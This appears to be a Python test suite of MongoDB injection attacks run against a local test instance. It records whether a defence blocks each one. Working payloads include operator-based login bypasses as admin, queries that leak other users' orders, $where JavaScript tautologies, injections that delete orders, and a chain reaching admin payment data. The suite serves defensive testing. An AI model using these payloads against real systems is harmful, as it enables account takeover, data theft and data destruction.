"""Injection attack suite (run ONLY against your own local test instance).

Each attack returns (success: bool, blocked_by: str|None, status: int, ms: float).
'success' means the attacker obtained the unauthorised effect described.
"""
from .client import Client
from app.db import root_db

LEGIT_USER, LEGIT_PW = "user1", "pw_user1"


def _blocked(r):
    try:
        return r.json().get("blocked_by")
    except Exception:
        return None


def _login_attack(body, need_admin=False):
    def run(cfg):
        c = Client(cfg)
        r, ms = c.post("/login", body)
        j = r.json() if r.headers.get("content-type", "").startswith("application/json") else {}
        ok = r.status_code == 200 and j.get("ok") is True
        if need_admin:
            ok = ok and j.get("role") == "admin"
        return ok, _blocked(r), r.status_code, ms
    return run


def _orders_attack(owner):
    def run(cfg):
        c = Client(cfg)
        c.login(LEGIT_USER, LEGIT_PW)           # legitimate low-privilege user
        r, ms = c.post("/orders/search", {"owner": owner})
        j = r.json() if r.status_code == 200 else {}
        leaked = j.get("ok") and any(o != LEGIT_USER for o in j.get("owners", []))
        return bool(leaked), _blocked(r), r.status_code, ms
    return run


def _where_attack(name):
    def run(cfg):
        c = Client(cfg)
        c.login(LEGIT_USER, LEGIT_PW)
        r, ms = c.post("/products/search", {"name": name})
        j = r.json() if r.status_code == 200 else {}
        # a nonexistent exact name must return 0; >1 means the filter was subverted
        return bool(j.get("ok") and j.get("count", 0) > 1), _blocked(r), r.status_code, ms
    return run


def _error_probe(cfg):
    """OWASP WSTG: special characters reaching a $where string trigger a DB error
    (information disclosure / evidence of injectable sink)."""
    c = Client(cfg)
    c.login(LEGIT_USER, LEGIT_PW)
    r, ms = c.post("/products/search", {"name": "'"})
    return r.status_code == 500, _blocked(r), r.status_code, ms


def _delete_attack(owner):
    def run(cfg):
        db = root_db()
        before = db.orders.count_documents({"status": "cancelled"})
        c = Client(cfg)
        c.login(LEGIT_USER, LEGIT_PW)
        r, ms = c.post("/orders/delete_cancelled", {"owner": owner})
        after = db.orders.count_documents({"status": "cancelled"})
        j = r.json() if r.headers.get("content-type", "").startswith("application/json") else {}
        # success = cancelled orders were actually destroyed beyond the
        # attacker's own (verified directly in the DB with the root account)
        return bool(r.status_code == 200 and j.get("deleted", 0) > 0
                    and after < before), _blocked(r), r.status_code, ms
    return run


def _escalation_chain(cfg):
    """Auth bypass as admin -> read admin-only payment data."""
    c = Client(cfg)
    r, ms = c.post("/login", {"username": "admin", "password": {"$ne": None}})
    if r.status_code != 200 or r.json().get("role") != "admin":
        return False, _blocked(r), r.status_code, ms
    c.token = r.json()["token"]
    r2, ms2 = c.get("/admin/payments")
    ok = r2.status_code == 200 and r2.json().get("count", 0) > 0
    return ok, _blocked(r2), r2.status_code, ms + ms2


# id, category, description, callable(cfg), destructive?
ATTACKS = [
    ("A1", "auth_bypass", "login password {$ne:null} as admin",
     _login_attack({"username": "admin", "password": {"$ne": None}}, True), False),
    ("A2", "auth_bypass", "login password {$gt:\"\"} as admin",
     _login_attack({"username": "admin", "password": {"$gt": ""}}, True), False),
    ("A3", "auth_bypass", "login password {$regex} as admin",
     _login_attack({"username": "admin", "password": {"$regex": "^Adm"}}, True), False),
    ("A4", "auth_bypass", "login both fields {$ne:null}",
     _login_attack({"username": {"$ne": None}, "password": {"$ne": None}}), False),
    ("B1", "data_disclosure", "orders owner {$ne:null}", _orders_attack({"$ne": None}), False),
    ("B2", "data_disclosure", "orders owner {$regex:.*}", _orders_attack({"$regex": ".*"}), False),
    ("B3", "data_disclosure", "orders owner {$in:[...]}",
     _orders_attack({"$in": ["user2", "user3"]}), False),
    ("C1", "js_injection", "$where tautology", _where_attack("' || '1'=='1"), False),
    ("C2", "js_injection", "$where numeric tautology",
     _where_attack("x' || this.price > 0 || 'a'=='b"), False),
    ("C3", "js_injection", "error-based probe with a quote character (OWASP WSTG)",
     _error_probe, False),
    ("D1", "data_destruction", "delete_cancelled owner {$ne:null}",
     _delete_attack({"$ne": None}), True),
    ("D2", "data_destruction", "delete_cancelled owner {$regex:.*}",
     _delete_attack({"$regex": ".*"}), True),
    ("E1", "privilege_escalation", "auth bypass as admin then read payments",
     _escalation_chain, False),
]
